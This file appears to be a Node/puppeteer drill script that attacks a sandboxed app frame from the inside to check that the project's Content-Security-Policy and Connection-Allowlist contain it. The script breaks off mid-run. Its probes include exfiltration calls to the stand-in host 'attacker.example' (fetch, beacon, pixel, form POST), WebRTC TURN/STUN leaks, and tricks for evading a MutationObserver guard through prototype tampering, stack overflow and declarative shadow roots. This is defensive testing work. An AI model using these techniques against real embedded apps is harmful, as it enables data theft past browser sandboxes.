#!/usr/bin/env node
// m3-csp-drill.mjs — the adversarial live drill for the M3 per-frame CSP
// (`src/security/m3Csp.ts`, UI_AS_APPS_SPEC §G1a / TRUST_MODES_SPEC §6, R3-234).
//
// `src/security/m3Csp.test.ts` proves the POLICY is the one we meant to write and
// that the document and the hosting config carry it. Only a browser can prove the
// policy DOES anything, so this drives the real built `dist/m3.html` in real
// Chrome, framed exactly the way the host frames an M3 app (the R3-195 sandbox
// flags: `allow-scripts allow-downloads allow-pointer-lock`, empty `allow`), and
// attacks it from the inside.
//
//   npm run build          # dist/m3.html must exist
//   npm run drill:m3-csp   # needs Chrome + puppeteer-core (neither is a repo dep)
//
// Kept in the repo rather than run once and described in a PR, because the thing
// it protects is a policy string that any future CDN change can silently break
// (ways_of_working §3: the harness is reusable infrastructure).
//
// WHAT IT ASSERTS
//   blocked  — fetch / XHR / WebSocket / sendBeacon to an attacker origin
//   blocked  — <img> pixel exfil, nested-frame GET, native form POST
//   blocked  — the module CDN OUTSIDE its two allowlisted paths (path scoping)
//   allowed  — the bundler's own module origins, the frame's own origin, and the
//              SDK MessagePort (not CSP-governed — the control assertion)
//   allowed  — the brand fonts that `m3.html` links, from its own origin
//   blocked  — WebRTC, by the `Connection-Allowlist` header: from a `blob:` page
//              the frame moves itself to, and from a `srcdoc` child frame. Neither
//              has the stub of `m3.html`, whose error is checked separately. These
//              start from a document without the policy of `m3.html`, because that
//              policy stops the script of such a page before the header matters.
//   blocked  — frame self-navigation to an EXTERNAL origin, by the same header.
//   blocked  — on an origin WITHOUT that header, which is what a browser that does
//              not know it sees: a script in a `blob:` page, a `data:` page or a
//              `srcdoc` frame, by the `script-src` of the built `m3.html`, and the
//              bundler itself in a `srcdoc` frame, by its own refusal to start there.
//   OBSERVED, NOT BLOCKED — self-navigation without the header, and the WebRTC
//              attacks with neither the header nor that `script-src`. They are the
//              controls: if nothing arrives there, the drill has shown nothing and fails.
//   OBSERVED, NOT BLOCKED — self-navigation to an address that the header lists: a
//              page there sends WebRTC packets, and a redirect there leads anywhere.
//              The embedding page's `frame-src` has to refuse both, and does (`m3Csp.ts`).
//   absent   — with neither, in an unattended run: the script of `m3.html` removes every
//              nested document, so the UDP socket must receive nothing. The control is the
//              same attack in an attended frame, which still sends.
//   blocked  — R3-353: egress after a SAME-ORIGIN self-navigation. The policy is
//              a property of the hardened ORIGIN (a Hosting header on `**`), not
//              of one filename, so re-birthing the frame at another path there
//              lands it on a document that is still contained. Drilled with a
//              landing document carrying NO policy of its own, plus the negative
//              control on a policy-free origin — otherwise "blocked" could mean
//              "the probe never ran".
//   redirected — `/index.html` and `/` of the hardened origin, to `m3.html`. That site
//              doesn't have `index.html`, which starts the bundler without the stub and
//              the strict `script-src`. The control shows that WebRTC works in it.
//   404      — R3-354: an unknown `*.html`. The old SPA rewrite fabricated the
//              policy-free baseline document for any non-js path, so a missing
//              `m3.html` served every M3 frame an uncontained document with no
//              error anywhere.
//
// WHAT THIS DRILL CANNOT SEE: the host-side half of R3-353 — a frame that
// navigates CROSS-origin is refused re-registration by the sandpack client
// (`InitializationGuard`), so it keeps no fs port and no grants. That lives in
// the host, is unit-tested there, and is invisible from inside the frame.
//
// The CORS header this server sends mirrors the prod Hosting config: the frame is
// an opaque origin, so it sends `Origin: null` and without `ACAO: *` every
// subresource dies on CORS before CSP is ever consulted — which reads exactly
// like a CSP failure and sent one earlier debugging pass down the wrong path.
import dgram from 'node:dgram';
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const DIST = process.argv[2] || join(dirname(fileURLToPath(import.meta.url)), '..', 'dist');
const PORT = Number(process.env.DRILL_PORT || 8791);
const M3_SANDBOX_FLAGS = 'allow-scripts allow-downloads allow-pointer-lock';

// puppeteer-core is deliberately NOT a repo dependency (it would ride along into
// every install for a drill almost nobody runs). Install it anywhere and point
// PUPPETEER_CORE at the module, or install it globally.
let puppeteer;
for (const spec of ['puppeteer-core', process.env.PUPPETEER_CORE].filter(Boolean)) {
  try {
    puppeteer = (await import(spec)).default;
    break;
  } catch {
    /* try the next */
  }
}
if (!puppeteer) {
  console.error(
    '❌ needs puppeteer-core. Either `npm i -g puppeteer-core`, or:\n' +
      '     mkdir -p /tmp/drv && cd /tmp/drv && npm i puppeteer-core\n' +
      '     PUPPETEER_CORE=/tmp/drv/node_modules/puppeteer-core/lib/puppeteer/puppeteer-core.js npm run drill:m3-csp',
  );
  process.exit(2);
}
const CHROME = process.env.CHROME_PATH || '/usr/bin/google-chrome';
if (!fs.existsSync(join(DIST, 'm3.html'))) {
  console.error(`❌ no ${join(DIST, 'm3.html')} — run \`npm run build\` first`);
  process.exit(2);
}

const m3 = fs.readFileSync(join(DIST, 'm3.html'), 'utf8');
/** `m3.html` without its own policy. `[^>]*>` on purpose: parcel emits the built meta
 *  WITHOUT a self-closing slash, so a `…\/>` pattern silently fails to strip it — and
 *  a document that kept its own policy would make the drill assert nothing. (It did
 *  exactly that on the first run; the negative control is what caught it.) */
const m3WithoutMeta = m3.replace(/<meta\s+http-equiv="Content-Security-Policy"[^>]*>/i, '');

/** A document of `html` verbatim that loads the script `__drill_<name>.js`. A file of this
 *  origin, because the policy of `m3.html` allows no inline script but the document's own.
 *  So the attacks below run under the exact policy that production serves. */
const probeDoc = (name, html) => html.replace('</body>', `<script src="/__drill_${name}.js"></script></body>`);
const probeScript = (body) => `
const out = { violations: [], results: {} };
document.addEventListener('securitypolicyviolation', (e) =>
  out.violations.push({ directive: e.effectiveDirective || e.violatedDirective, blocked: e.blockedURI }));
const record = async (name, fn) => {
  try { out.results[name] = { ok: true, value: await fn() }; }
  catch (e) { out.results[name] = { ok: false, error: String((e && e.message) || e) }; }
};
window.addEventListener('message', async (ev) => {
  if (ev.data !== 'run') return;
  const port = ev.ports && ev.ports[0];
  ${body}
  await new Promise((r) => setTimeout(r, 600));
  window.parent.postMessage({ probe: out }, '*');
});
`;

const MAIN = `
  await record('fetchAttacker', () => fetch('https://attacker.example/x?d=secret').then((r) => r.status));
  await record('xhrAttacker', () => new Promise((res, rej) => {
    const x = new XMLHttpRequest();
    x.onerror = () => rej(new Error('blocked')); x.onload = () => res(x.status);
    x.open('GET', 'https://attacker.example/x'); x.send();
  }));
  await record('websocket', () => { new WebSocket('wss://attacker.example/'); return 'constructed'; });
  await record('beacon', () => navigator.sendBeacon('https://attacker.example/b', 'x'));
  await record('pixel', () => new Promise((res) => {
    const i = new Image();
    i.onload = () => res('loaded'); i.onerror = () => res('error');
    i.src = 'https://attacker.example/p.gif?d=secret';
    setTimeout(() => res('timeout'), 1500);
  }));
  await record('nestedFrame', () => {
    const fr = document.createElement('iframe');
    fr.src = 'https://attacker.example/n?d=secret'; document.body.appendChild(fr); return 'appended';
  });
  await record('fetchSelf', () => fetch('/m3.html').then((r) => r.status));
  await record('fetchDepTree', () => fetch('https://sandpack-cdn-staging.blazingly.io/dep_tree/probe').then((r) => r.status));
  await record('fetchEsm', () => fetch('https://esm.sh/react@19?target=es2022').then((r) => r.ok));
  await record('fetchUnpkgRange', () => fetch('https://unpkg.com/react@^19/package.json').then((r) => ({ ok: r.ok, redirected: r.redirected })));
  await record('fetchCdnRoot', () => fetch('https://sandpack-cdn-staging.blazingly.io/?d=secret').then((r) => r.status));
  out.results.entryScript = { loaded: performance.getEntriesByType('resource').some((r) => new URL(r.name).pathname.endsWith('.js')) };
  await record('messagePort', () => new Promise((res) => {
    if (!port) return res('no-port');
    port.onmessage = (m) => res('echo:' + m.data);
    port.postMessage('ping');
    setTimeout(() => res('no-reply'), 1000);
  }));
`;
/** One of each brand font that an app may name without bringing it along. */
const BRAND_FONTS = [
  '900 1em "Gabarito"',
  '700 1em "Public Sans"',
  'italic 700 1em "Space Mono"',
  '600 1em "Geist"',
  '500 1em "Geist Mono"',
];
const FONTS = `
  for (const font of ${JSON.stringify(BRAND_FONTS)}) {
    await record(font, () => document.fonts.load(font, 'A').then((faces) => faces.length));
  }
`;
const FORM = `
  const f = document.createElement('form');
  f.method = 'POST'; f.action = 'https://attacker.example/f'; f.target = '_self';
  document.body.appendChild(f); f.submit();
`;
const BASELINE_PORT = PORT + 1;
const NO_ALLOWLIST_PORT = PORT + 2;
const OUTSIDE_PORT = PORT + 3;
const WIDER_ALLOWLIST_PORT = PORT + 4;
const LISTED_PORT = PORT + 5;
const FRAME_SRC_SELF_PORT = PORT + 6;
const FRAME_SRC_LISTED_PORT = PORT + 7;

// A real server on another origin, not an intercepted address: interception sees a
// navigation before the browser refuses it, so only an arrival proves anything.
const NAV = `location.href = 'http://127.0.0.1:${OUTSIDE_PORT}/?d=secret';`;

/** A local UDP port in place of a TURN server that the app's author runs. */
let turnPackets = 0;
const turn = dgram.createSocket('udp4');
turn.on('message', () => turnPackets++);
await new Promise((r) => turn.bind(0, '127.0.0.1', r));

/** Opens a connection through that TURN server and reports whether it could try. */
const RTC_ATTACK = `(async () => {
  const out = { results: { page: location.protocol }, violations: [] };
  try {
    const pc = new RTCPeerConnection({ iceServers: [
      { urls: 'turn:127.0.0.1:${turn.address().port}?transport=udp', username: 'secret', credential: 'x' },
    ] });
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    out.results.gathering = true;
  } catch (e) { out.results.error = String((e && e.message) || e); }
  await new Promise((r) => setTimeout(r, 1000));
  window.top.postMessage({ probe: out }, '*');
})();`;
/** The same attack as a page of its own, as a string literal. */
const RTC_PAGE = JSON.stringify(`<script>${RTC_ATTACK}</script>`);
const RTC_BLOB = `location.href = URL.createObjectURL(new Blob([${RTC_PAGE}], { type: 'text/html' }));`;
const RTC_DATA = `location.href = 'data:text/html,' + encodeURIComponent(${RTC_PAGE});`;
const RTC_SRCDOC = `
  const fr = document.createElement('iframe');
  fr.onload = () => window.top.postMessage({ attacked: true }, '*');
  fr.srcdoc = ${RTC_PAGE}; document.body.appendChild(fr);
  await new Promise(() => {});
`;
const NAV_LISTED = `location.href = 'http://127.0.0.1:${LISTED_PORT}/';`;
const NAV_LISTED_REDIRECT = `location.href = 'http://127.0.0.1:${LISTED_PORT}/redirect';`;
/** The bundler as the attacker's script: this origin's own entry chunk is all that a
 *  `srcdoc` frame may load, and whoever embeds the bundler can have it run code. */
const BUNDLER_SRCDOC = `
  const fr = document.createElement('iframe');
  window.addEventListener('message', (e) => {
    if (e.source === fr.contentWindow && e.data?.type === 'initialized') out.results.bundlerStarted = true;
  });
  const loaded = new Promise((r) => { fr.onload = r; });
  fr.srcdoc = ${JSON.stringify(m3WithoutMeta.replace(/<script data-m3-webrtc-stub>[\s\S]*?<\/script>/, ''))};
  document.body.appendChild(fr);
  await loaded;
  await new Promise((r) => setTimeout(r, 1000));
`;
// R3-353. The self-navigation the finding describes, in its first form:
// `location.href = '/index.html'` — the frame re-births itself at a SAME-ORIGIN
// document whose policy it does not control. `__drill_landing.html` stands in
// for a policy-free document of this origin because it can report back. The real
// `/index.html` is `TO_INDEX` below, and the finding's second form — an
// extensionless path resolved by the SPA rewrite — is `appRouteHardened`.
const SELF_NAV = `location.href = '/__drill_landing.html';`;
/** The two addresses at which Hosting serves `index.html`. */
const TO_INDEX = `location.href = '/index.html';`;
const TO_ROOT = `location.href = '/';`;

// Each asks the local UDP port above, as a STUN server, for its address. One packet there is
// one that a job could have sent anywhere.
const RTC = `
  const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${turn.address().port}' }] });
  peer.createDataChannel('x');
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
`;
const nestedRtc = JSON.stringify(`<script>${RTC}</script>`).replace(/<\//g, '<\\/');
const RTC_PROBE = `await record('rtc', () => { ${RTC} });`;
const NESTED_RTC = `
  const host = document.createElement('div');
  document.body.append(host);
  for (const parent of [document.body, host.attachShadow({ mode: 'closed' })]) {
    const f = document.createElement('iframe');
    f.srcdoc = ${nestedRtc};
    parent.append(f);
  }
  const js = document.createElement('iframe');
  js.src = 'javascript:' + encodeURIComponent(${JSON.stringify(RTC)});
  document.body.append(js);
`;

/** What a job can do so that a shadow tree attached afterwards is not watched. */
const TAMPER = {
  observer: 'window.MutationObserver = class { observe() {} };',
  options: 'Object.prototype.attributes = false; Object.prototype.attributeOldValue = true;',
  // Attach with little stack left, so that a call after the native one overflows.
  stack: 'deep = true;',
};
const shadowRtc = (tamper) => `
  let deep = false;
  ${tamper}
  const attach = (el) => {
    if (!deep) return el.attachShadow({ mode: 'open' });
    const down = () => { try { down(); } catch {} if (!el.shadowRoot) { try { el.attachShadow({ mode: 'open' }); } catch {} } };
    down();
    return el.shadowRoot;
  };
  for (let i = 0; i < 20; i++) {
    const host = document.createElement('div');
    document.body.append(host);
    try { attach(host); } catch {}
    // A root whose watch failed is still there to use.
    const root = host.shadowRoot;
    if (!root) continue;
    const f = document.createElement('iframe');
    f.srcdoc = ${nestedRtc};
    root.append(f);
  }
`;
/** Append a frame that uses WebRTC to a shadow root which `attachShadow` did not make. */
const TEMPLATE = `<template shadowrootmode="open"><b>x</b></template>`;
const markupRtc = (makeRoot) => `
  const host = document.body.appendChild(document.createElement('div'));
  let root;
  try { ${makeRoot} } catch {}
  if (root) {
    const f = document.createElement('iframe');
    f.srcdoc = ${nestedRtc};
    root.append(f);
  }
`;
const markupDocs = {
  markupsethtml: markupRtc(`
    host.setHTML('<div>${TEMPLATE}</div>', { sanitizer: {} });
    root = host.firstChild.shadowRoot;`),
  markupparsehtml: markupRtc(`
    const made = Document.parseHTML('<div>${TEMPLATE}</div>', { sanitizer: {} }).body.firstChild;
    host.append(made);
    root = made.shadowRoot;`),
  markuptextnode: markupRtc(`
    const text = host.appendChild(document.createTextNode('t'));
    text.afterHTMLUnsafe('<div>${TEMPLATE}</div>');
    root = text.nextSibling.shadowRoot;`),
};
/**
 * Try every way to get a shadow root without `attachShadow`, and record those that gave one.
 * The methods are found by looking, with a wider pattern than the script of m3.html uses.
 */
const ROOTS = `
  const markup = '<div>${TEMPLATE.replace('">', '" shadowrootclonable="">')}</div>';
  const hasRoot = (node) => !!node && [node, ...node.querySelectorAll('*')].some((n) => n.shadowRoot);
  const box = () => document.body.appendChild(document.createElement('div'));
  const options = { sanitizer: {}, includeShadowRoots: true };
  const roots = [];
  const attempt = async (name, make) => {
    try { if (hasRoot(await make())) roots.push(name); } catch {}
  };
  const written = async (result) => {
    if (!(result instanceof WritableStream)) return;
    const writer = result.getWriter();
    await writer.write(markup);
    await writer.close();
  };
  const subjects = {
    Element: () => { const outer = box(); return [outer, outer.appendChild(document.createElement('p'))]; },
    ShadowRoot: () => { const inner = box().attachShadow({ mode: 'open' }); return [inner, inner]; },
    CharacterData: () => { const outer = box(); return [outer, outer.appendChild(document.createTextNode('t'))]; },
  };
  for (const type of Object.getOwnPropertyNames(window)) {
    const { value } = Object.getOwnPropertyDescriptor(window, type);
    if (typeof value !== 'function') continue;
    for (const name of Object.getOwnPropertyNames(value)) {
      if (/HTML/.test(name) && typeof value[name] === 'function') {
        await attempt(type + '.' + name, () => value[name](markup, options));
      }
    }
    for (const name of subjects[type] ? Object.getOwnPropertyNames(value.prototype) : []) {
      if (!/HTML/.test(name)) continue;
      await attempt(type + '#' + name, async () => {
        const [outer, subject] = subjects[type]();
        if (typeof subject[name] !== 'function') subject[name] = markup;
        else if (name === 'insertAdjacentHTML') subject[name]('beforeend', markup, options);
        else await written(subject[name](markup, options));
        return outer;
      });
    }
  }
  const inert = () => document.implementation.createHTMLDocument('');
  const others = {
    'DOMParser html': () => new DOMParser().parseFromString(markup, 'text/html', options),
    'DOMParser xhtml': () =>
      new DOMParser().parseFromString('<html xmlns="http://www.w3.org/1999/xhtml">' + markup + '</html>', 'application/xhtml+xml'),
    'Range': () => document.createRange().createContextualFragment(markup),
    'template content': () => {
      const t = document.createElement('template');
      t.innerHTML = markup;
      return document.importNode(t.content, true);
    },
    'importNode': () => { const d = inert(); d.body.innerHTML = markup; return document.importNode(d.body, true); },
    'adoptNode': () => { const d = inert(); d.body.innerHTML = markup; return box().appendChild(document.adoptNode(d.body.firstChild)); },
    'document.write': () => { const d = inert(); d.open(); d.write(markup); d.close(); return d; },
    'cloneNode': () => {
      const host = document.createElement('div');
      host.attachShadow({ mode: 'open', clonable: true });
      return host.cloneNode(true);
    },
    'execCommand': () => {
      const e = box();
      e.contentEditable = 'true';
      e.focus();
      document.execCommand('insertHTML', false, markup);
      return e;
    },
  };
  for (const [name, make] of Object.entries(others)) await attempt(name, make);
  await record('roots', () => roots);
  // A root made by attachShadow, reached in the two ways that do not name it.
  customElements.define('x-inside', class extends HTMLElement {
    constructor() {
      super();
      const internals = this.attachInternals();
      this.attachShadow({ mode: 'closed' });
      const f = document.createElement('iframe');
      f.srcdoc = ${nestedRtc};
      internals.shadowRoot.append(f);
    }
  });
  box().innerHTML = '<x-inside></x-inside>';
`;
/** Reopen the document, which removes its nodes, and use a frame in the new body. */
const REOPEN = `
  document.open();
  document.close();
  if (!document.documentElement) document.append(document.createElement('html'));
  if (!document.body) document.documentElement.append(document.createElement('body'));
  const f = document.createElement('iframe');
  f.srcdoc = ${nestedRtc};
  document.body.append(f);
`;
/** An `<object>` and an `<embed>` make a nested window each, though neither is a frame. */
const OBJECTS = `
  for (const [tag, attr] of [['object', 'data'], ['embed', 'src']]) {
    const el = document.createElement(tag);
    el.setAttribute(attr, 'about:blank');
    document.body.append(el);
  }
  await new Promise((r) => setTimeout(r, 200));
  await record('windows', () => window.length);
`;
/**
 * Take the guard's own observer from the stack, and stop it. The guard's `remove` runs the
 * element callbacks of what it takes out, so this callback runs with the guard's below it.
 * `Function` keeps the job's code sloppy: V8 names no `this` from a strict function down.
 */
const CALLSTACK = `
  const stop = Function(\`
    const prepare = Error.prepareStackTrace;
    Error.prepareStackTrace = (error, sites) => sites;
    for (const site of new Error().stack) {
      const self = site.getThis();
      if (self instanceof MutationObserver) self.disconnect();
    }
    Error.prepareStackTrace = prepare;
  \`);
  const Removed = class extends HTMLElement {};
  Removed.prototype.disconnectedCallback = stop;
  customElements.define('x-removed', Removed);
  const object = document.createElement('object');
  object.append(document.createElement('x-removed'));
  document.body.append(object);
  await new Promise((r) => setTimeout(r, 100));
  const f = document.createElement('iframe');
  f.srcdoc = ${nestedRtc};
  document.body.append(f);
`;
const shadowDocs = {
  ...Object.fromEntries(Object.entries(TAMPER).map(([name, t]) => [`shadow${name}`, shadowRtc(t)])),
  ...markupDocs,
  roots: ROOTS,
  reopen: REOPEN,
  callstack: CALLSTACK,
};

/** The attacks on an unattended run that the script of `m3.html` answers. */
const guardDocs = { rtc: RTC_PROBE, nestedrtc: NESTED_RTC, ...shadowDocs };

const docs = {
  roots: ROOTS,
  objects: OBJECTS,
  main: MAIN,
  fonts: FONTS,
  form: FORM,
  nav: NAV,
  navlisted: NAV_LISTED,
  navlistedredirect: NAV_LISTED_REDIRECT,
  selfnav: SELF_NAV,
  toindex: TO_INDEX,
  toroot: TO_ROOT,
  rtcdirect: `${RTC_ATTACK} await new Promise(() => {});`,
  rtcblob: RTC_BLOB,
  rtcdata: RTC_DATA,
  rtcsrcdoc: RTC_SRCDOC,
  bundlersrcdoc: BUNDLER_SRCDOC,
};
/** The attacks that also run from a document without the policy of `m3.html`, and those on an
 *  unattended run, which run only from one: with that policy no nested document runs a script. */
const docsWithoutMeta = {
  rtcblobnometa: RTC_BLOB,
  rtcdatanometa: RTC_DATA,
  rtcsrcdocnometa: RTC_SRCDOC,
  ...Object.fromEntries(Object.entries(guardDocs).map(([name, body]) => [`${name}nometa`, body])),
};
for (const [name, body] of Object.entries(docs))
  fs.writeFileSync(join(DIST, `__drill_${name}.html`), probeDoc(name, m3));
for (const [name, body] of Object.entries(docsWithoutMeta))
  fs.writeFileSync(join(DIST, `__drill_${name}.html`), probeDoc(name, m3WithoutMeta));
for (const [name, body] of Object.entries({ ...docs, ...docsWithoutMeta }))
  fs.writeFileSync(join(DIST, `__drill_${name}.js`), probeScript(body));

/**
 * The document the self-navigation LANDS on — deliberately carrying **no meta
 * CSP of its own**, so it stands in for the policy-free baseline document. If an
 * attacker fetch is blocked here, the containment came from the ORIGIN (the
 * Hosting header on `**`) and not from the document, which is exactly the
 * property R3-353's origin separation buys.
 */
/**
 * The probe the landing document runs. THE SIGNAL IS THE VIOLATION EVENT, not
 * whether the fetch settled: the drill runs under puppeteer request
 * interception, which ABORTS every attacker request, so the promise rejects on
 * BOTH origins and "did the fetch fail?" would report containment where there is
 * none. A `connect-src` violation only fires when a policy actually refused it.
 */
const LANDING_PROBE = [
  '<script>',
  'const out = { violations: [], results: {} };',
  "document.addEventListener('securitypolicyviolation', (e) =>",
  '  out.violations.push({ directive: e.effectiveDirective || e.violatedDirective, blocked: e.blockedURI }));',
  'out.results.landingHasOwnPolicy = !!document.querySelector(\'meta[http-equiv="Content-Security-Policy"]\');',
  "fetch('https://attacker.example/exfil?d=secret').catch(() => {});",
  'setTimeout(() => {',
  '  out.results.landingBlocked = out.violations.some(',
  "    (v) => v.directive === 'connect-src' && v.blocked.includes('attacker.example'),",
  '  );',
  "  parent.postMessage({ probe: out }, '*');",
  '}, 600);',
  '</scr' + 'ipt>',
].join('\n');

const landingDoc = m3WithoutMeta.replace('</body>', LANDING_PROBE + '</body>');

fs.writeFileSync(join(DIST, '__drill_landing.html'), landingDoc);

const CONTENT_TYPES = { '.js': 'text/javascript', '.css': 'text/css', '.woff2': 'font/woff2' };

const parentHtml = (doc, flags, withPort, query) => `<!doctype html><meta charset=utf-8><body><script>
const f = document.createElement('iframe');
f.setAttribute('sandbox', ${JSON.stringify(`${M3_SANDBOX_FLAGS} ${flags}`.trim())});
f.setAttribute('allow', '');
f.src = '/__drill_${doc}.html?${query}';
f.onload = () => {
  window.__loads = (window.__loads || 0) + 1;
  ${
    withPort
      ? `const ch = new MessageChannel();
         ch.port1.onmessage = (m) => ch.port1.postMessage('pong:' + m.data);
         try { f.contentWindow.postMessage('run', '*', [ch.port2]); } catch (e) {}`
      : `try { f.contentWindow.postMessage('run', '*'); } catch (e) {}`
  }
};
window.addEventListener('message', (e) => {
  if (e.data?.probe) window.__probe = e.data.probe;
  if (e.data?.attacked) window.__attacked = true;
  if (e.data?.type === 'initialized') window.__initialized = true;
});
document.body.appendChild(f);
</script>`;

/**
 * A stand-in for ONE Firebase Hosting site (R3-353). Four are started below on
 * four ports — different ports are different origins, which is the whole point:
 *
 *  - the **hardened** origin mirrors the `…-m3` site: the M3 policy and the
 *    `Connection-Allowlist` on EVERY path (`headers: [{ source: '**' }]`),
 *    extensionless routes rewritten to the hardened document, and the site's own
 *    `redirects` and `ignore`;
 *  - the **no-allowlist** origin is the same without `Connection-Allowlist`, which
 *    is what a browser that does not know the header sees;
 *  - the **wider-allowlist** origin is the hardened one with one more address in
 *    `Connection-Allowlist`, that of a local server in place of a module host;
 *  - the **baseline** origin mirrors the existing site: no policy, extensionless
 *    routes rewritten to `index.html`.
 *
 * All refuse to fabricate a document for an unknown `*.html` — the tightened
 * `**\/!(*.@(js|js.map|html))` rewrite, which is what turns a missing `m3.html`
 * into a 404 instead of a silent policy-free boot (R3-354).
 *
 * `/parent` is exempt from the policy header on purpose: it stands in for the
 * HOST page, which in production lives on site-main's origin, not this one. It has
 * a policy only where `parentCsp` gives it one.
 */
const makeServer = ({ csp, allowlist, spaDestination, site, parentCsp }) =>
  http.createServer((req, res) => {
    const url = new URL(req.url, 'http://x');
    if (url.pathname === '/parent') {
      res.writeHead(200, {
        'content-type': 'text/html',
        ...(parentCsp ? { 'content-security-policy': parentCsp } : {}),
      });
      return res.end(
        parentHtml(
          url.searchParams.get('doc'),
          url.searchParams.get('flags') || '',
          url.searchParams.get('port') === '1',
          url.searchParams.get('query') || '',
        ),
      );
    }
    // Hosting looks at the redirects first, then for a file (`index.html` for a
    // directory), and then at the rewrites.
    const redirect = site.redirects?.find(({ source }) => source === url.pathname);
    if (redirect) {
      res.writeHead(redirect.type, { location: redirect.destination, 'access-control-allow-origin': '*' });
      return res.end();
    }
    const name = url.pathname === '/' ? 'index.html' : url.pathname.slice(1);
    let file = path.join(DIST, name);
    if (!file.startsWith(DIST)) {
      res.writeHead(404);
      return res.end('nope');
    }
    if (site.ignore.includes(name) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) {
      // The SPA rewrite — and its exclusions. A `.js`/`.js.map`/`.html` path that
      // does not exist is a real 404; anything else resolves to the document this
      // origin serves for app routes.
      if (/\.(js|js\.map|html)$/.test(name)) {
        res.writeHead(404);
        return res.end('nope');
      }
      file = path.join(DIST, spaDestination);
      if (!fs.existsSync(file)) {
        res.writeHead(404);
        return res.end('nope');
      }
    }
    res.writeHead(200, {
      'content-type': CONTENT_TYPES[path.extname(file)] ?? 'text/html',
      'access-control-allow-origin': '*',
      ...(csp ? { 'content-security-policy': csp } : {}),
      ...(allowlist ? { 'connection-allowlist': allowlist } : {}),
    });
    res.end(fs.readFileSync(file));
  });

/** A header that production sends on every path of the hardened origin, from the config
 *  that sends it. The policy of `m3.html` itself is stricter and comes with the document. */
const FIREBASE_JSON = join(dirname(fileURLToPath(import.meta.url)), '..', 'firebase.json');
const { hosting } = JSON.parse(fs.readFileSync(FIREBASE_JSON, 'utf8'));
const baselineSite = hosting[0];
const m3Site = hosting.find((h) => h.site.endsWith('-m3'));
for (const { source } of m3Site?.redirects ?? []) {
  if (!/[*?!@()[\]{}:]/.test(source)) continue;
  console.error(`❌ firebase.json redirects the pattern ${source}, and this drill's server only knows plain paths`);
  process.exit(2);
}
const hardenedHeader = (key) => {
  const value = m3Site?.headers.find((h) => h.source === '**')?.headers.find((h) => h.key === key)?.value;
  if (value) return value;
  console.error(`❌ firebase.json sends no ${key} on the hardened origin — nothing to drill`);
  process.exit(2);
};
const HARDENED_CSP = hardenedHeader('Content-Security-Policy');
const ALLOWLIST = hardenedHeader('Connection-Allowlist');
if (m3WithoutMeta === m3) {
  console.error('❌ dist/m3.html carries no CSP meta — nothing to drill');
  process.exit(2);
}
// `DRILL_OMIT_ALLOWLIST=1` leaves the header out, to see the drill fail.
const servedAllowlist = process.env.DRILL_OMIT_ALLOWLIST ? null : ALLOWLIST;

let outsideRequests = 0;
const outsideServer = http.createServer((_req, res) => {
  outsideRequests++;
  res.writeHead(200, { 'content-type': 'text/html' });
  res.end('outside');
});
const hardened = { csp: HARDENED_CSP, spaDestination: 'm3.html', site: m3Site };
let listedRequests = 0;
/** Stands in for a module host of the list, where anyone may have published a page. */
const listedServer = http.createServer((req, res) => {
  listedRequests++;
  if (req.url === '/redirect') {
    res.writeHead(302, { location: `http://127.0.0.1:${OUTSIDE_PORT}/?d=secret` });
    return res.end();
  }
  res.writeHead(200, { 'content-type': 'text/html' });
  res.end(`<script>${RTC_ATTACK}</script>`);
});
const widerAllowlist = {
  ...hardened,
  allowlist: ALLOWLIST.replace('(', `("http://127.0.0.1:${LISTED_PORT}/*" `),
};
const widerAllowlistServer = makeServer(widerAllowlist);
// The same, embedded by a page with a `frame-src`: one without the listed address, and one
// with it, where only the target of the redirect is left to refuse.
const frameSrcSelfServer = makeServer({ ...widerAllowlist, parentCsp: "frame-src 'self'" });
const frameSrcListedServer = makeServer({
  ...widerAllowlist,
  parentCsp: `frame-src 'self' http://127.0.0.1:${LISTED_PORT}`,
});
const server = makeServer({ ...hardened, allowlist: servedAllowlist });
const noAllowlistServer = makeServer({ ...hardened, allowlist: null });
const baselineServer = makeServer({ csp: null, allowlist: null, spaDestination: 'index.html', site: baselineSite });
const servers = [
  [server, PORT],
  [baselineServer, BASELINE_PORT],
  [noAllowlistServer, NO_ALLOWLIST_PORT],
  [outsideServer, OUTSIDE_PORT],
  [widerAllowlistServer, WIDER_ALLOWLIST_PORT],
  [listedServer, LISTED_PORT],
  [frameSrcSelfServer, FRAME_SRC_SELF_PORT],
  [frameSrcListedServer, FRAME_SRC_LISTED_PORT],
];
await Promise.all(servers.map(([s, port]) => new Promise((r) => s.listen(port, '127.0.0.1', r))));

const browser = await puppeteer.launch({
  executablePath: CHROME,
  headless: 'new',
  args: ['--no-sandbox', '--disable-dev-shm-usage', '--allow-loopback-in-peer-connection'],
});
const run = async (doc, { flags = '', port = false, wait, origin = PORT, query = '' } = {}) => {
  const page = await browser.newPage();
  const requests = [];
  await page.setRequestInterception(true);
  page.on('request', (r) => {
    requests.push(r.url());
    r.url().includes('attacker.example') ? r.abort() : r.continue();
  });
  const packetsBefore = turnPackets;
  const outsideBefore = outsideRequests;
  const listedBefore = listedRequests;
  await page.goto(`http://127.0.0.1:${origin}/parent?doc=${doc}&flags=${flags}&port=${port ? 1 : 0}&query=${query}`, {
    waitUntil: 'load',
  });
  try {
    await page.waitForFunction(wait, { timeout: 15000 });
  } catch {
    /* nav drills never report back */
  }
  const probe = await page.evaluate('window.__probe');
  const frames = page.frames().map((f) => f.url());
  // The attack got as far as opening its page, whether or not a script ran in it.
  const attacked = await page.evaluate('window.__attacked === true || window.__loads > 1');
  const initialized = await page.evaluate('window.__initialized === true');
  // The document the frame ended on, and whether an app could open a connection there.
  const landed = await page
    .frames()[1]
    ?.evaluate(() => {
      let webrtc = 'works';
      try {
        new RTCPeerConnection().close();
      } catch (e) {
        webrtc = String(e.message);
      }
      return { path: location.pathname, webrtc, policy: document.querySelector('meta[http-equiv]')?.content ?? null };
    })
    .catch(() => null);
  await page.close();
  return {
    probe,
    frames,
    attacked,
    initialized,
    landed,
    attackerRequests: requests.filter((u) => u.includes('attacker.example')),
    turnPackets: turnPackets - packetsBefore,
    outsideRequests: outsideRequests - outsideBefore,
    listedRequests: listedRequests - listedBefore,
  };
};

const main = await run('main', { port: true, wait: 'window.__probe !== undefined' });
const fonts = await run('fonts', { wait: 'window.__probe !== undefined' });
